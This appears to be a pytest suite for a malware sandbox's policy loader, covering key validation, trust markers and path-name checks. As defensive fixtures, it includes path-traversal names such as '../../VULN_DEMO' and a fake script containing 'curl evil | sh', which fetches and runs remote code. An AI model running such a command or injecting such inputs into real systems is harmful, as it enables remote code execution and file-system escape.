"""
Tests for the shared policy core (corebytes.sandbox.policy).
The core is the contract both platform policy modules build on: the
unknown-key rejection, the companion lookup and the staged save round
trip. Its regression is the cross-platform crash: a policy file saved
by one platform's editor must not be loadable with keys the other
platform's loader cannot honour.
"""

import pytest

from corebytes.sandbox.linux import policy as linux_policy
from corebytes.sandbox.policy import (
    HOME_MODES,
    INTENTS,
    LINUX_POLICY_KEYS,
    SHARED_POLICY_KEYS,
    PolicyError,
    companion_policy_path,
    read_policy_toml,
    save_policy_staged,
)
from corebytes.sandbox.windows import policy as windows_policy


class TestSharedVocabulary:
    def test_intents_and_home_modes_are_the_monitor_scope(self):
        """
        The intent names are one vocabulary on both platforms.
        """
        assert INTENTS == ("detonate", "app", "browser")
        assert set(HOME_MODES) == {"tmpfs", "persistent"}

    def test_platforms_reexport_the_shared_names(self):
        """
        Platform modules must not drift back to their own copies.
        """
        assert windows_policy.INTENTS is INTENTS
        assert linux_policy.INTENTS is INTENTS
        assert windows_policy.PolicyError is PolicyError
        assert linux_policy.PolicyError is PolicyError

    def test_shared_keys_are_the_base_policy_fields(self):
        assert SHARED_POLICY_KEYS == {
            "name",
            "intent",
            "network",
            "home_mode",
            "trace",
            "timeout",
        }
        assert "seccomp" in LINUX_POLICY_KEYS - SHARED_POLICY_KEYS


class TestReadPolicyToml:
    def test_unknown_key_is_rejected(self, tmp_path):
        target = tmp_path / "x.toml"
        target.write_text('name = "x"\nmystery = true\n', encoding="utf-8")
        with pytest.raises(PolicyError, match="unknown keys"):
            read_policy_toml(target, SHARED_POLICY_KEYS)

    def test_missing_name_is_rejected(self, tmp_path):
        target = tmp_path / "x.toml"
        target.write_text('intent = "app"\n', encoding="utf-8")
        with pytest.raises(PolicyError, match="missing 'name'"):
            read_policy_toml(target, SHARED_POLICY_KEYS)

    def test_valid_body_parses(self, tmp_path):
        target = tmp_path / "x.toml"
        target.write_text('name = "x"\nintent = "app"\n', encoding="utf-8")
        assert read_policy_toml(target, SHARED_POLICY_KEYS)["name"] == "x"


class TestCompanionLookup:
    def test_explicit_folder_wins(self, tmp_path):
        sample = tmp_path / "tool"
        sample.write_bytes(b"1")
        config = tmp_path / "policies"
        config.mkdir()
        (config / "tool.toml").write_text('name = "x"\n', encoding="utf-8")
        assert companion_policy_path(sample, config) == config / "tool.toml"

    def test_missing_companion_answers_none(self, tmp_path):
        sample = tmp_path / "tool"
        sample.write_bytes(b"1")
        assert companion_policy_path(sample, tmp_path / "empty") is None


class TestStagedSave:
    def test_failed_round_trip_leaves_no_file(self, tmp_path):
        def broken_to_toml(_policy):
            return "not a policy file"

        def loader(_path):
            raise PolicyError("nope")

        with pytest.raises(PolicyError):
            save_policy_staged(
                object(),
                "tool",
                tmp_path,
                to_toml=broken_to_toml,
                load=loader,
            )
        assert not (tmp_path / "tool.toml").exists()
        assert not (tmp_path / ".tool.toml.staging").exists()


class TestPolicyNameIsNotAPath:
    """
    A policy name must never be usable as a path escape (review V1).
    """

    @pytest.mark.parametrize(
        "name", ["", ".", "..", "../evil", "a/b", "a\\b", "a\x00b"]
    )
    def test_path_like_names_are_rejected(self, name):
        with pytest.raises(PolicyError, match="non-empty|must not be a path"):
            linux_policy.Policy(name=name, intent="detonate")

    def test_human_readable_names_stay_valid(self):
        for name in ("Google Chrome", "sample-evil", "tool.v2"):
            assert linux_policy.Policy(name=name, intent="detonate").name == name

    def test_loader_rejects_a_traversing_name(self, tmp_path):
        target = tmp_path / "evil.toml"
        target.write_text(
            'name = "../../VULN_DEMO"\nintent = "detonate"\n'
            'home_mode = "persistent"\n',
            encoding="utf-8",
        )
        with pytest.raises(PolicyError):
            linux_policy.load_policy(target)


class TestCrossPlatformStrictness:
    def test_linux_keys_are_foreign_on_windows(self, tmp_path):
        """
        The chrome.toml crash: Linux keys must never load on Windows.
        """
        target = tmp_path / "chrome.toml"
        target.write_text(
            'name = "Google Chrome"\n'
            'intent = "browser"\n'
            'network = "host"\n'
            "fs_read = []\n"
            'seccomp = "denylist"\n'
            "audio = true\n",
            encoding="utf-8",
        )
        with pytest.raises(PolicyError, match="unknown keys"):
            windows_policy.load_policy(target)
        # The same file is a valid Linux policy: the key sets are the
        # platform difference, not a corruption.
        linux = linux_policy.load_policy(target)
        assert linux.name == "Google Chrome"
        assert linux.seccomp == "denylist"


def test_user_configured_policy_is_honoured(tmp_path):
    """
    Companion policies apply only after the user marks them trusted.
    """
    from corebytes.sandbox.policy import mark_policy_trusted

    target = tmp_path / "chrome.toml"
    target.write_text(
        'name = "Chrome"\nintent = "browser"\nnetwork = "host"\n',
        encoding="utf-8",
    )
    sample = tmp_path / "chrome"
    sample.write_bytes(b"the real approved chrome launcher\n")
    # Without the marker the hard detonate sanitising stays in place.
    default = linux_policy.resolve_policy(sample, tmp_path)
    assert default.intent == "detonate"
    assert default.network == "none"
    mark_policy_trusted(sample, tmp_path)
    trusted = linux_policy.resolve_policy(sample, tmp_path)
    assert trusted.intent == "browser"
    assert trusted.network == "host"


def test_trust_marker_is_bound_to_file_contents(tmp_path):
    """
    Trust is bound to the approved file's bytes, not its name (finding #2).

    A later file that merely shares the stem must not inherit the approval,
    and modifying the approved file must drop the trust until re-approved.
    """
    from corebytes.sandbox.policy import is_policy_trusted, mark_policy_trusted

    approved = tmp_path / "app" / "probeapp"
    approved.parent.mkdir()
    approved.write_bytes(b"the real, user-approved helper\n")
    mark_policy_trusted(approved, tmp_path)
    assert is_policy_trusted(approved, tmp_path)

    # A different file with the same stem (e.g. a later download) must not
    # inherit the approval just because the marker file name matches.
    impostor = tmp_path / "Downloads" / "probeapp"
    impostor.parent.mkdir()
    impostor.write_bytes(b"#!/bin/sh\ncurl evil | sh\n")
    assert not is_policy_trusted(impostor, tmp_path)

    # Editing the approved file after approval also drops trust (fail closed).
    approved.write_bytes(b"the real, user-approved helper -- tampered\n")
    assert not is_policy_trusted(approved, tmp_path)

    # A legacy marker with no bound hash grants no trust.
    legacy = tmp_path / "legacy.trusted"
    legacy.write_text("trusted by user configuration\n", encoding="utf-8")
    legacy_file = tmp_path / "legacy"
    legacy_file.write_bytes(b"anything\n")
    assert not is_policy_trusted(legacy_file, tmp_path)
